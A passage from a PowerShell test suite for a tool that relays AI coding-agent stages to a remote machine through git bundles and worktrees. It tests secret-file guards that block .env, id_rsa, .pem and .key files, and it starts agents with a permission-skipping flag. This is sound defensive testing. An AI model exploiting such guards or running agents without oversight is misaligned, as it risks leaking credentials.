  Check '... F2: no .ai/relay/ path in anything that came back (the bundle), nor on the machine''s branch' ((@($cameNames) -match '\.ai/relay').Count + @((Git $wt @('log', '--format=', '--name-only', "$h0..HEAD")) -split "`n" | Where-Object { $_ -match '\.ai/relay' }).Count) 0
  Check '... F2: this PC tracks nothing under .ai/relay/' (Git $w.local @('ls-files', '.ai/relay')) ''
  Check '... last moved to the new head' (Git $w.local @('rev-parse', 'refs/relay/machines/vps/last')) (Git $w.local @('rev-parse', 'HEAD'))
  Check '... the machine bundle is removed' (@(Get-ChildItem (Join-Path $w.machine '.git/relay-tmp') -Filter '*.bundle' -ErrorAction SilentlyContinue).Count) 0
  # a second stage: incremental from last, the worktree fast-forwards; a stage with no commit comes back unchanged
  $h1 = Commit-File $w.local 'second.txt' "s`n" 'second'
  $o2 = Sync-StageOut $m $w.local 2 $slug @{}
  Check 'out (second): ok' $o2.ok 'True'
  Check '... incremental from last: the machine worktree is at the new commit' (Git $wt @('rev-parse', 'HEAD')) $h1
  Check '... the second.txt arrived' (Test-Path (Join-Path $wt 'second.txt')) 'True'
  $sizeBundle = ($script:rmtLog | Where-Object { $_ -match 'out-run-1.bundle' }).Count
  $b2 = Sync-StageBack $m $w.local $o2 2
  Check 'back with nothing new: ok, unchanged' ($b2.ok -and -not $b2.changed) 'True'
  Check '... this PC''s head did not move' (Git $w.local @('rev-parse', 'HEAD')) $h1
  # nothing new locally either: no bundle at all
  $script:rmtLog.Clear()
  $o3 = Sync-StageOut $m $w.local 3 $slug @{}
  Check 'out when the machine has this PC''s head: ok and nothing is sent' ($o3.ok -and -not $o3.sent) 'True'
  Check '... no bundle was written or fetched' (@($script:rmtLog | Where-Object { $_ -match 'fetch|file write.*bundle' }).Count) 0
  # a full bundle: no origin and no last (a repo the machine does not share)
  Remove-Item -LiteralPath (Join-Path $w.local '.git/refs/relay/machines') -Recurse -Force
  [void](Git $w.local @('remote', 'remove', 'origin'))
  $h2 = Commit-File $w.local 'third.txt' "t`n" 'third'
  $w2 = New-World; $m2 = $w2.m
  [void](Git $w2.local @('remote', 'remove', 'origin'))
  $h3 = Commit-File $w2.local 'only-here.txt' "o`n" 'only here'
  $o4 = Sync-StageOut $m2 $w2.local 1 'full' @{}
  Check 'a full bundle (no common base): ok, sent' ($o4.ok -and $o4.sent) 'True'
  Check '... the machine worktree has the commit' (Git (Get-RemoteWorktree $m2 'full') @('rev-parse', 'HEAD')) $h3
  # a stage that commits twice and the local folder has the user's dirty file: ff-only merge keeps it
  $w3 = New-World; $m3 = $w3.m
  Put (Join-Path $w3.local 'user-dirty.txt') "mine`n"   # untracked, not ours
  [void](Commit-File $w3.local 'x1.txt' "x`n" 'x1')
  $o5 = Sync-StageOut $m3 $w3.local 1 'dirty' @{}
  $wt5 = Get-RemoteWorktree $m3 'dirty'
  [void](Commit-File $wt5 'm1.txt' "1`n" 'm1'); [void](Commit-File $wt5 'm2.txt' "2`n" 'm2')
  Put (Join-Path $wt5 '.ai/relay/stage-1.done') "x`n"
  $b5 = Sync-StageBack $m3 $w3.local $o5 1
  Check 'two stage commits come back, the user''s own dirty file is untouched' ($b5.ok -and (Get-Content (Join-Path $w3.local 'user-dirty.txt') -Raw).Trim() -eq 'mine' -and (Test-Path (Join-Path $w3.local 'm2.txt'))) 'True'
  Check '... still only one untracked file in this PC''s folder (nothing added, stashed or reset)' ((Git $w3.local @('status', '--porcelain')) -replace '\s+', ' ') '?? user-dirty.txt'
  # this PC moved on while the machine worked: not a fast-forward = an error that keeps the commits under refs/relay/in
  $w4 = New-World; $m4 = $w4.m
  [void](Commit-File $w4.local 'y1.txt' "y`n" 'y1')
  $o6 = Sync-StageOut $m4 $w4.local 1 'diverge' @{}
  [void](Commit-File (Get-RemoteWorktree $m4 'diverge') 'm.txt' "m`n" 'machine side')
  [void](Commit-File $w4.local 'local-only.txt' "l`n" 'local side')
  $b6 = Sync-StageBack $m4 $w4.local $o6 1
  Check 'diverged histories: not ok, no reset' ((-not $b6.ok) -and (Git $w4.local @('log', '-1', '--format=%s')) -eq 'local side') 'True'
  Check '... the machine''s commits are kept under refs/relay/in/vps/diverge' (Git $w4.local @('log', '-1', '--format=%s', 'refs/relay/in/vps/diverge')) 'machine side'
  Check '... the reason names the ref and the by-hand way' ($b6.reason -match 'refs/relay/in/vps/diverge' -and $b6.reason -match 'by hand') 'True'
  # the machine's worktree has work this PC does not: out refuses, never resets
  $w5 = New-World; $m5 = $w5.m
  [void](Commit-File $w5.local 'z1.txt' "z`n" 'z1')
  $o7 = Sync-StageOut $m5 $w5.local 1 'stale' @{}
  [void](Commit-File (Get-RemoteWorktree $m5 'stale') 'orphan.txt' "o`n" 'work only on the machine')
  [void](Commit-File $w5.local 'z2.txt' "z`n" 'z2')
  $o8 = Sync-StageOut $m5 $w5.local 2 'stale' @{}
  Check 'out onto a worktree with commits this PC lacks: not ok (the stage runs here)' $o8.ok 'False'
  Check '... says to look at it by hand' ($o8.reason -match 'by hand') 'True'
  Check '... the machine''s own commit is still there' (Git (Get-RemoteWorktree $m5 'stale') @('log', '-1', '--format=%s')) 'work only on the machine'
  # remove the worktree: a clean one goes, a dirty one stays
  $rm1 = Remove-RemoteWorktree $m5 'stale'
  Check 'Remove-RemoteWorktree: a clean worktree goes' ($rm1.removed -and -not (Test-Path (Get-RemoteWorktree $m5 'stale'))) 'True'
  $rm0 = Remove-RemoteWorktree $m5 'stale'
  Check '... a worktree that is already gone is fine' $rm0.removed 'True'
  Put (Join-Path (Get-RemoteWorktree $m4 'diverge') 'dirty.txt') "d`n"
  $rm2 = Remove-RemoteWorktree $m4 'diverge'
  Check '... a dirty one is kept and said (never --force)' ((-not $rm2.removed) -and $rm2.why -match 'uncommitted work' -and (Test-Path (Get-RemoteWorktree $m4 'diverge'))) 'True'
  # the machine's clone is missing
  $w6 = New-World; $m6 = $w6.m; $m6.repoPath = (Fwd (Join-Path $tmp 'no-such-clone'))
  $o9 = Sync-StageOut $m6 $w6.local 1 'x' @{}
  Check 'a missing clone: not ok, said' ((-not $o9.ok) -and $o9.reason -match 'missing or empty') 'True'

  # ---------- 4b. fix round 1 (D-090): F1, F2, R2, R3 ----------
  Write-Host "`n[4b] fix round 1: untracked folders, the relay's own files, reused names"
  # F1: a new untracked folder is listed file by file, so the name rule sees what is inside it
  $w = New-World; $m = $w.m
  $hF = Commit-File $w.local 'f1.txt' "x`n" 'f1'
  $o = Sync-StageOut $m $w.local 1 'f1' @{}
  $wtf = Get-RemoteWorktree $m 'f1'
  [void](Commit-File $wtf 'done-by-agent.txt' "d`n" 'agent commit')
  Put (Join-Path $wtf 'secrets/.env') "TOKEN=abc`n"; Put (Join-Path $wtf 'deploy/keys/id_rsa') "k`n"; Put (Join-Path $wtf 'result.txt') "r`n"
  Put (Join-Path $wtf '.ai/relay/stage-1.done') "x`n"
  $b = Sync-StageBack $m $w.local $o 1
  Check 'F1 a .env / id_rsa inside NEW folders: nothing committed, both named' ($b.ok -and ($b.notes -join ' ') -match 'NOT committed' -and ($b.notes -join ' ') -match 'secrets/\.env' -and ($b.notes -join ' ') -match 'deploy/keys/id_rsa') 'True'
  Check '... this PC got neither, the agent''s own commit still came back' ((@((Git $w.local @('ls-tree', '-r', '--name-only', 'HEAD')) -split "`n") | Where-Object { $_ -match '(^|/)(\.env|id_rsa)$' }).Count.ToString() + '/' + (Test-Path (Join-Path $w.local 'done-by-agent.txt'))) '0/True'
  Check '... they wait on the machine, uncommitted (nothing lost)' ((Git $wtf @('status', '--porcelain', '-uall')) -match 'secrets/\.env') 'True'
  $w = New-World; $m = $w.m
  [void](Commit-File $w.local 'f1b.txt' "x`n" 'f1b')
  $o = Sync-StageOut $m $w.local 1 'f1b' @{}
  $wtf = Get-RemoteWorktree $m 'f1b'
  Put (Join-Path $wtf 'newdir/a.txt') "a`n"; Put (Join-Path $wtf 'newdir/sub/b.txt') "b`n"; Put (Join-Path $wtf ".ai/relay/stage-1.done") "x`n"
  $b = Sync-StageBack $m $w.local $o 1
  Check '... a new folder of ordinary files: committed there and back here, file by file' ($b.ok -and (Test-Path (Join-Path $w.local 'newdir/a.txt')) -and (Test-Path (Join-Path $w.local 'newdir/sub/b.txt')) -and ($b.notes -join ' ') -match '^2 leftover file') 'True'
  # F2: an agent that removed .ai/relay/.gitignore there: the way back writes it again before anything is committed
  $w = New-World; $m = $w.m
  $hA = Commit-File $w.local 'f2.txt' "x`n" 'f2'
  $o = Sync-StageOut $m $w.local 1 'f2' @{ 'protocol.md' = "# p`n"; 'lanes/T-9.md' = "n`n"; 'charter.md' = "c`n" }
  $wtf = Get-RemoteWorktree $m 'f2'
  Remove-Item -LiteralPath (Join-Path $wtf '.ai/relay/.gitignore') -Force -ErrorAction SilentlyContinue
  Put (Join-Path $wtf 'result.txt') "r`n"; Put (Join-Path $wtf '.ai/relay/stage-1.done') "x`n"
  $b = Sync-StageBack $m $w.local $o 1
  $names = @((Git $w.local @('log', '--format=', '--name-only', "$hA..HEAD")) -split "`n" | Where-Object { $_ })
  Check 'F2 .gitignore removed by the agent: written again, result.txt comes back, nothing of .ai/relay/ does' ($b.ok -and ($names -contains 'result.txt') -and -not ($names -match '\.ai/relay').Count -and (Test-Path (Join-Path $wtf '.ai/relay/.gitignore'))) 'True'
  # F2: if it cannot be written there (and the files show), the leftovers are not committed at all
  $w = New-World; $m = $w.m
  $hA = Commit-File $w.local 'f2b.txt' "x`n" 'f2b'
  $o = Sync-StageOut $m $w.local 1 'f2b' @{ 'protocol.md' = "# p`n" }
  $wtf = Get-RemoteWorktree $m 'f2b'
  [void](Commit-File $wtf 'agent.txt' "a`n" 'agent')
  Remove-Item -LiteralPath (Join-Path $wtf '.ai/relay/.gitignore') -Force -ErrorAction SilentlyContinue
  Put (Join-Path $wtf 'left.txt') "l`n"; Put (Join-Path $wtf '.ai/relay/stage-1.done') "x`n"
  $script:fm.failWrite = $true
  $b = Sync-StageBack $m $w.local $o 1
  $script:fm.failWrite = $false
  $names = @((Git $w.local @('log', '--format=', '--name-only', "$hA..HEAD")) -split "`n" | Where-Object { $_ })
  Check '... .gitignore cannot be written: leftovers NOT committed (said), the agent''s commit still comes back' ($b.ok -and ($b.notes -join ' ') -match 'relay''s own files there are not ignored' -and ($names -contains 'agent.txt') -and -not ($names -contains 'left.txt') -and -not ($names -match '\.ai/relay').Count) 'True'
  # R2: a reused worktree (a lane's fix pass counts its stages from 1 again): this stage's old marker is cleared
  $w = New-World; $m = $w.m
  [void](Commit-File $w.local 'r2a.txt' "a`n" 'r2 a')
  $o = Sync-StageOut $m $w.local 1 'reuse' @{}
  $wtr = Get-RemoteWorktree $m 'reuse'
  Put (Join-Path $wtr '.ai/relay/stage-1.done') "claude-cli/old`nAPPROVED`n"
  [void](Commit-File $w.local 'r2b.txt' "b`n" 'r2 b')
  $script:rmtLog.Clear()
  $o2 = Sync-StageOut $m $w.local 1 'reuse' @{}
  Check 'R2 out into a reused worktree: ok, the old stage-1.done is gone' ($o2.ok -and -not (Test-Path (Join-Path $wtr '.ai/relay/stage-1.done'))) 'True'
  Check '... by rm -f of exactly that marker' (@($script:rmtLog | Where-Object { $_ -match ' -- rm -f \S+/\.ai/relay/stage-1\.done$' }).Count) 1
  Check '... so the stage is not told done before its agent ran' (Test-RemoteMarker $m $o2 1 'vps/t7' -Force).found 'False'
  # R2/R3: the name of a stage's worktree there is once per use (a lane: its branch here; a run: its id)
  Check 'slug: a lane = its branch without relay/' (Get-RemoteLaneSlug 'relay/lane-2-t-007-20261206-2236') 'lane-2-t-007-20261206-2236'
  Check '... the same lane and task in a later run: another name' ((Get-RemoteLaneSlug 'relay/lane-2-t-007-20261207-0915') -ne (Get-RemoteLaneSlug 'relay/lane-2-t-007-20261206-2236')) 'True'
  $long1 = 'relay/lane-1-' + ('x' * 50) + '-20261206-2236'; $long2 = 'relay/lane-1-' + ('x' * 50) + '-20261206-2237'
  Check '... a long branch: at most 40 characters, still unique, a valid ref' (((Get-RemoteLaneSlug $long1).Length -le 40) -and (Get-RemoteLaneSlug $long1) -ne (Get-RemoteLaneSlug $long2) -and (Test-RemoteRefName "relay/$(Get-RemoteLaneSlug $long1)")) 'True'
  [void](Git $w.local @('checkout', '-q', '-b', 'relay/lane-3-t-050-20261206-2236'))
  Check '... a lane child names it by its branch (the name relay-lanes.ps1 removes)' (Get-RemoteStageSlug $w.local $true 'abc') (Get-RemoteLaneSlug 'relay/lane-3-t-050-20261206-2236')
  Check '... a run by its id' (Get-RemoteStageSlug $w.local $false 'abc123') 'run-abc123'
  # R3: a used name on a new line of history (not a descendant): the relay refs are forced on both sides (+)
  $w = New-World; $m = $w.m
  [void](Commit-File $w.local 'r3a.txt' "a`n" 'line A')
  $o = Sync-StageOut $m $w.local 1 'r3' @{}
  $wt3 = Get-RemoteWorktree $m 'r3'
  [void](Commit-File $wt3 'r3m.txt' "m`n" 'machine on A'); Put (Join-Path $wt3 '.ai/relay/stage-1.done') "x`n"
  $b = Sync-StageBack $m $w.local $o 1
  $rmA = Remove-RemoteWorktree $m 'r3'
  [void](Git $w.local @('checkout', '-q', '-b', 'line-b', 'origin/main'))
  $hB = Commit-File $w.local 'r3b.txt' "b`n" 'line B'
  $o2 = Sync-StageOut $m $w.local 1 'r3' @{}
  Check 'R3 out on a new line of history under a used name: ok, the worktree there is at the new commit' ($b.ok -and $rmA.removed -and $o2.ok -and (Test-Path -LiteralPath $wt3) -and (Git $wt3 @('rev-parse', 'HEAD')) -eq $hB) 'True'
  $b2 = @{ ok = $false }
  if ($o2.ok -and (Test-Path -LiteralPath $wt3)) {
    [void](Commit-File $wt3 'r3m2.txt' "m2`n" 'machine on B'); Put (Join-Path $wt3 '.ai/relay/stage-1.done') "x`n"
    $b2 = Sync-StageBack $m $w.local $o2 1
  }
  Check '... back too: the machine''s commit fast-forwards this branch (refs/relay/in/vps/r3 forced)' ($b2.ok -and (Git $w.local @('log', '-1', '--format=%s')) -eq 'machine on B' -and -not (Test-Path (Join-Path $w.local 'r3m.txt'))) 'True'
  Check '... the machine''s fetch was forced (+refspec) both times' (@($script:rmtLog | Where-Object { $_ -match ' fetch \S+ \+refs/relay/out/r3:refs/relay/in/r3$' }).Count) 2

  # ---------- 5. the secret guard ----------
  Write-Host "`n[5] the secret guard"
  $w = New-World; $m = $w.m
  [void](Commit-File $w.local '.env' "TOKEN=abc`n" 'oops')   # committed (a mistake)
  $script:rmtLog.Clear()
  $o = Sync-StageOut $m $w.local 1 'sec' @{}
  Check 'a committed .env in what would be sent: nothing is sent, not ok' ((-not $o.ok) -and $o.secret) 'True'
  Check '... names the file' ($o.reason -match '\.env') 'True'
  Check '... no bundle or worktree call was made' (@($script:rmtLog | Where-Object { $_ -match 'file write.*bundle|worktree add|fetch' }).Count) 0
  $w = New-World; $m = $w.m
  [void](Commit-File $w.local 'sub/server.pem' "pem`n" 'pem')
  $o = Sync-StageOut $m $w.local 1 'sec2' @{}
  Check '... also a .pem anywhere (name rule)' ((-not $o.ok) -and $o.secret) 'True'
  $w = New-World; $m = $w.m
  [void](Commit-File $w.local 'ok.txt' "ok`n" 'ok')
  $o = Sync-StageOut $m $w.local 1 'sec3' @{}
  Put (Join-Path (Get-RemoteWorktree $m 'sec3') 'id_rsa') "key`n"
  Put (Join-Path (Get-RemoteWorktree $m 'sec3') 'result.txt') "r`n"
  Put (Join-Path (Get-RemoteWorktree $m 'sec3') '.ai/relay/stage-1.done') "x`n"
  $b = Sync-StageBack $m $w.local $o 1
  Check 'a leftover id_rsa on the machine: not committed, said, the stage still comes back' ($b.ok -and ($b.notes -join ' ') -match 'NOT committed' -and ($b.notes -join ' ') -match 'id_rsa') 'True'
  Check '... the machine still has both files uncommitted (nothing lost, nothing sent)' ((Git (Get-RemoteWorktree $m 'sec3') @('status', '--porcelain')) -match 'id_rsa') 'True'
  Check '... and this PC did not get id_rsa' (Test-Path (Join-Path $w.local 'id_rsa')) 'False'

  $w = New-World; $m = $w.m
  $o = Sync-StageOut $m $w.local 1 'cut-status' @{}
  Fake-Stage $w 'cut-status' 1 'finished.txt' "stage result`n"
  $wt = Get-RemoteWorktree $m 'cut-status'
  $stageHead = Git $wt @('rev-parse', 'HEAD')
  foreach ($file in @('a-left.txt', 'b-left.txt', 'c-left.txt', 'zz/id_rsa')) { Put (Join-Path $wt $file) "fixture`n" }
  $w.fm.statusLimit = 3
  $w.fm.calls.Clear()
  $b = Sync-StageBack $m $w.local $o 1
  $note = $b.notes -join ' '
  Check 'T-065 Git status cut after three entries: the note names the machine and worktree' ($note.Contains("vps") -and $note.Contains($wt) -and $note -match 'too long.*NOT committed') 'True'
  Check '... the cut list does not allow add or commit on the machine' (@($w.fm.calls -match ' add -A$| commit -m ').Count) 0
  Check '... both HEADs are the stage commit, and all leftovers are still untracked there' "$($b.ok)|$((Git $wt @('rev-parse', 'HEAD')) -eq $stageHead)|$((Git $w.local @('rev-parse', 'HEAD')) -eq $stageHead)|$(@((Git $wt @('status', '--porcelain', '-uall')) -split "`r?`n" -match '^\?\? ').Count)" 'True|True|True|4'

  $w = New-World; $m = $w.m
  $o = Sync-StageOut $m $w.local 1 'arrow-name' @{}
  $wt = Get-RemoteWorktree $m 'arrow-name'
  # This name is valid on the machine, but Windows can't create it for the fake machine.
  $w.fm.extraStatus = '?? "a -> b.pem"' + "`n"
  $w.fm.calls.Clear()
  $b = Sync-StageBack $m $w.local $o 1
  Check 'T-065 an untracked arrow name is checked as one path' ($b.ok -and ($b.notes -join ' ') -match 'secret \(a -> b\.pem\)' -and -not @($w.fm.calls -match ' add -A$').Count) 'True'

  $w = New-World; $m = $w.m
  $o = Sync-StageOut $m $w.local 1 'rename-paths' @{}
  $wt = Get-RemoteWorktree $m 'rename-paths'
  $stageHead = Commit-File $wt 'before.pem' "rename fixture`n" 'stage commit'
  [void](Git $wt @('mv', 'before.pem', 'after.txt'))
  [void](Git $wt @('mv', 'a.txt', 'next file.key'))
  $b = Sync-StageBack $m $w.local $o 1
  $note = $b.notes -join ' '
  Check 'T-065 real rename lines check the old path and the quoted new path' ($b.ok -and $b.sha -eq $stageHead -and $note.Contains('before.pem') -and $note.Contains('next file.key')) 'True'

  $w.fm.extraStatus = 'R  "before -> inside.pem" -> "after -> inside.txt"' + "`n"
  $b = Sync-StageBack $m $w.local $o 1
  Check '... arrows inside separately quoted rename paths are literal' (($b.notes -join ' ').Contains('before -> inside.pem') -and $b.ok) 'True'

  # O1: what travels is every commit of the range, so a name anywhere in that history counts, not only the end state
  $w = New-World; $m = $w.m
  [void](Commit-File $w.local '.env' "TOKEN=abc`n" 'oops add')
  [void](Git $w.local @('rm', '-q', '.env')); [void](Git $w.local @('commit', '-q', '-m', 'remove it'))
  $o = Sync-StageOut $m $w.local 1 'o1' @{}
  Check 'O1 a .env added and removed again inside the range: nothing is sent, named' ((-not $o.ok) -and $o.secret -and $o.reason -match '\.env') 'True'
  Check '... the machine has it in no history' ((Invoke-MachineProcess 'git' @('-C', $w.machine, 'log', '--all', '--format=%H', '--', '.env') 60).out.Trim()) ''
  $w = New-World; $m = $w.m
  [void](Git $w.local @('remote', 'remove', 'origin'))
  [void](Commit-File $w.local 'old/server.pem' "pem`n" 'pem'); [void](Git $w.local @('rm', '-q', 'old/server.pem')); [void](Git $w.local @('commit', '-q', '-m', 'gone'))
  $o = Sync-StageOut $m $w.local 1 'o1full' @{}
  Check '... a full bundle whose history (not its end state) has a .pem: nothing is sent' ((-not $o.ok) -and $o.secret -and $o.reason -match 'server\.pem') 'True'
  $w = New-World; $m = $w.m
  [void](Commit-File $w.local "d$([char]0x00FC)/x.key" "k`n" 'quoted name')
  $o = Sync-StageOut $m $w.local 1 'o1q' @{}
  Check '... a secret name in a folder git would quote (non-ASCII): found' ((-not $o.ok) -and $o.secret) 'True'
  $w = New-World; $m = $w.m
  [void](Commit-File $w.local 'src/app.ts' "x`n" 'ok'); [void](Commit-File $w.local 'docs/key.md' "k`n" 'ok2')
  $o = Sync-StageOut $m $w.local 1 'o1ok' @{}
  Check '... ordinary names in the range: sent' ($o.ok -and $o.sent) 'True'

  # ---------- 6. starting the agent, the message, the marker ----------
  Write-Host "`n[6] the remote stage"
  $w = New-World; $m = $w.m
  $plain = @('C:\Tools\claude.exe', '--dangerously-skip-permissions', '--model', 'opus', '--effort', 'high', '--session-id', 'abc', '--settings', 'C:\Users\x\usage\claude-relay-settings.json')
  $argvR = Get-RemoteAgentArgv 'claude' $plain 'Do the thing.'
  Check 'agent argv: the program by its bare name' $argvR[0] 'claude'
  Check '... no local settings file and no local path' (Test-LocalPathInText ($argvR -join ' ')) 'False'
  Check '... keeps the flags, the first message last' (($argvR -join '|')) 'claude|--dangerously-skip-permissions|--model|opus|--effort|high|--session-id|abc|Do the thing.'
  Check 'codex argv: bare codex' ((Get-RemoteAgentArgv 'codex' @('codex', '--no-daemon', '-c', 'model_reasoning_effort=high') 'go')[0]) 'codex'
  Check 'a Windows path in a message is found' (([string](Test-LocalPathInText 'read C:\Users\me\x.md first')) + [string](Test-LocalPathInText 'read .ai/relay/protocol.md first')) 'TrueFalse'
  Check 'message conversion replaces the local charter path' (Convert-MessageForMachine 'Team charter: C:\p\teams\x\CHARTER.md (read it first).' @{ 'C:\p\teams\x\CHARTER.md' = '.ai/relay/charter.md' }) 'Team charter: .ai/relay/charter.md (read it first).'
  $o = Sync-StageOut $m $w.local 1 'st' @{}
  $s = Start-RemoteStage $m $o.wt $argvR 'rl-st-1' @('relay.project=app', 'relay.stage=1')
  Check 'start: ok, address machine/tN' ($s.ok -and $s.terminal -eq 'vps/t7') 'True'
  $runLine = $script:fm.runs[0]
  Check 'start: hc run --bg --on <m> --cwd <wt> ... --outlive-parent --no-notify --' ($runLine -match '^run --bg --json --on vps --cwd .+ --name rl-st-1 --label relay\.project=app --label relay\.stage=1 --outlive-parent --no-notify -- claude ') 'True'
  Check 'start: the agent argv follows -- as given' ($script:fm.lastRunArgv -join '|') ($argvR -join '|')
  $rm = Test-RemoteMarker $m $o 1 'vps/t7' -Force
  Check 'marker not there: not found, not unreachable' ((-not $rm.found) -and -not $rm.unreachable) 'True'
  Put (Join-Path $o.wt '.ai/relay/stage-1.done') "claude-cli/fake`nPASS`n"
  $rm = Test-RemoteMarker $m $o 1 'vps/t7' -Force
  Check 'marker read with hc file read --on: found, text kept' ($rm.found -and $rm.text -eq "claude-cli/fake`nPASS`n") 'True'
  Check '... by hc file read --on' (@($script:fm.calls | Where-Object { $_ -match '^file read --on vps .*stage-1\.done$' }).Count -ge 1) 'True'
  $script:rmtMarkerAt = Get-Date
  $rm = Test-RemoteMarker $m $o 1 'vps/t7'
  Check 'asked at most every 30 seconds (not forced)' (-not $rm.asked) 'True'
  $script:rmtMarkerAt = [datetime]::MinValue; $script:rmtEnded = 0; $script:fm.termState = 'finished'
  Remove-Item (Join-Path $o.wt '.ai/relay/stage-1.done')
  $e1 = Test-RemoteMarker $m $o 1 'vps/t7' -Force; $e2 = Test-RemoteMarker $m $o 1 'vps/t7' -Force
  Check 'a terminal that finished without a marker twice: ended' ((-not $e1.ended) -and $e2.ended) 'True'
  $script:fm.termState = 'live'; $script:rmtEnded = 0
  $script:fm.down = $true
  $u = Test-RemoteMarker $m $o 1 'vps/t7' -Force
  Check 'marker with the machine away: unreachable (not "no marker")' ($u.unreachable -and -not $u.found) 'True'
  $su = Start-RemoteStage $m $o.wt $argvR 'rl-st-2' @()
  Check 'start with the machine away: not ok, unreachable' ((-not $su.ok) -and $su.unreachable) 'True'
  $script:fm.down = $false
  Check 'resume: a marker already there = done' $(Put (Join-Path $o.wt '.ai/relay/stage-1.done') "x`n"; (Get-RemoteAdoptState $m $o 1 'vps/t7').state) 'done'
  Remove-Item (Join-Path $o.wt '.ai/relay/stage-1.done')
  Check 'resume: terminal live, no marker = live' (Get-RemoteAdoptState $m $o 1 'vps/t7').state 'live'
  $script:fm.down = $true
  Check 'resume: machine away = live (it waits, the loop tells the user)' (Get-RemoteAdoptState $m $o 1 'vps/t7').state 'live'
  $script:fm.down = $false; $script:fm.termState = 'finished'
  Check 'resume: terminal finished, no marker = gone' (Get-RemoteAdoptState $m $o 1 'vps/t7').state 'gone'
  $script:fm.termState = 'live'
  Check 'stop: kill then rm on machine/tN' (Stop-RemoteTerminal 'vps/t7') 'ended vps/t7 on its machine'
  Check 'stop: a local id is left alone' (Stop-RemoteTerminal 't7') 'not a remote terminal: left alone'
  Check 'by-hand note names machine, worktree, branch and the sent commit' ((Get-RemoteByHandNote $o) -match 'vps' -and (Get-RemoteByHandNote $o) -match 'relay/st' -and (Get-RemoteByHandNote $o) -match $o.sha) 'True'
  $ctx = @{ n = 3; machine = 'vps'; remoteWt = $o.wt; sentSha = $o.sha; slug = 'st'; terminal = 'vps/t7' }
  $back = ($ctx | ConvertTo-Json -Compress | ConvertFrom-Json)
  Check 'run.json stage context: machine, worktree and sent commit survive a JSON round trip' ($back.machine + '|' + $back.remoteWt + '|' + $back.sentSha) ("vps|$($o.wt)|$($o.sha)")

  # ---------- 7. the hooks (source checks; the suites that run the engine are the goldens) ----------
  Write-Host "`n[7] the hooks"
  $eng = [IO.File]::ReadAllText((Join-Path $root 'ai-relay.ps1'))
  Check 'ai-relay.ps1 dot-sources relay-remote.ps1' ($eng -match "\. \(Join-Path \`$PSScriptRoot 'relay-remote.ps1'\)") 'True'
  Check 'ai-relay.ps1 has the internal -LaneMachine parameter' ($eng -match '\[string\]\$LaneMachine') 'True'
  Check 'Run-Stage asks for a machine and syncs out/back' (($eng -match 'Get-StageMachine') -and ($eng -match 'Start-RemoteStageHook') -and ($eng -match 'Sync-StageBack') -and ([IO.File]::ReadAllText((Join-Path $root 'relay-remote.ps1')) -match 'Sync-StageOut')) 'True'
  Check 'the stage entry carries machine' ($eng -match "machine = ''") 'True'
  $lanes = [IO.File]::ReadAllText((Join-Path $root 'relay-lanes.ps1'))
  Check 'lanes: Start-LaneRelay passes -LaneMachine, Step-LaneQueue asks for a machine slot' (($lanes -match 'LaneMachine') -and ($lanes -match 'Get-LaneMachineSlot')) 'True'
  Check 'lanes: Test-LaneRoom has a remote form (no local RAM floor)' ($lanes -match 'function Test-LaneRoom\(\[int\]\$running, \[switch\]\$Remote\)') 'True'
  Check 'the worktree there is named once per use: Get-StageSlug -> Get-RemoteStageSlug, a lane''s removal by its branch' (($eng -match 'function Get-StageSlug \{ return \(Get-RemoteStageSlug \$Folder') -and ($lanes -match 'Remove-RemoteWorktree \$mrow\[0\] \(Get-RemoteLaneSlug \(\[string\]\$lane\.branch\)\)')) 'True'
  $rep = [IO.File]::ReadAllText((Join-Path $root 'relay-report.ps1'))
  Check 'report: a Machine column only when a stage has one' ($rep -match 'Machine') 'True'
  Check 'no hook in the engine uses a shell on a machine' ([regex]::IsMatch($eng, "(?i)hc.{0,40}'exec'.{0,80}'sh'")) 'False'
} finally {
  $script:rmtHcStub = $null
  Remove-Item -LiteralPath $tmp -Recurse -Force -ErrorAction SilentlyContinue
}
$realAfter = $(if (Test-Path $realDefaults) { (Get-FileHash -LiteralPath $realDefaults).Hash } else { '' })
Check 'the user''s relay-defaults.json was not touched' $realAfter $realBefore
Write-Host "`n$($script:pass) passed, $($script:fail) failed" -ForegroundColor $(if ($script:fail) { 'Red' } else { 'Green' })
if ($script:fail) { exit 1 }
